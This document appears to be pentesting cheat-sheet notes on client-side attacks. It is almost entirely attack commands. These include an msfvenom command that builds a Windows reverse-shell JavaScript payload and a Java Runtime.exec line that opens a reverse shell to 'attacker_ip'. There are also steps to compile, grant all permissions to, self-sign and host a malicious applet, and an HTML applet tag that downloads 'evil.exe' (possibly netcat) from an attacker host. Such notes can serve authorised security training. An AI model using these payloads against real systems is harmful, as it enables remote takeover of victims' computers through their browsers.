## Goals
* To attack from client-side application.

## JavaScript payload
Unicode javascript payload
* `msfvenom -p windows/shell_reverse_tcp LHOST=victim-ip LPORT=443 -f js_le -e generic/none`

## Java Applet
Run reverse shell from Java
* `f = Runtime.getRuntime().exec("cmd.exe /c " + expath + " attacker_ip attacker_listen_port -e cmd.exe");`

Compile Java appliet
* May need to use applicable Java: `/usr/lib/jvm/java-8-openjdk-i386/bin/`
* `javac -source 1.7 -target 1.7 Java.java`

Add permission
* `echo “Permissions: all-permissions” > /root/manifest.txt`

Create jar file
* `jar cvf Java.jar Java.class`

Sign Java Applet
* `keytool -genkey -alias signapplet -keystore mykeystore -keypass mykeypass -storepass password123`
* `jarsigner -keystore mykeystore -storepass password123 -keypass mykeypass -signedjar SignedJava.jar Java.jar signapplet`

Copy Java Applet to web server
* `cp Java.class SignedJava.jar /var/www/html/`

Create html file with embedded Java applet
* `echo '<applet width="1" height="1" id="Java Secure" code="Java.class" archive="SignedJava.jar"><param name="1" value="http://attacker-ip:80/evil.exe"></applet>' > /var/www/html/java.html`
* evil.exe can be nc.exe.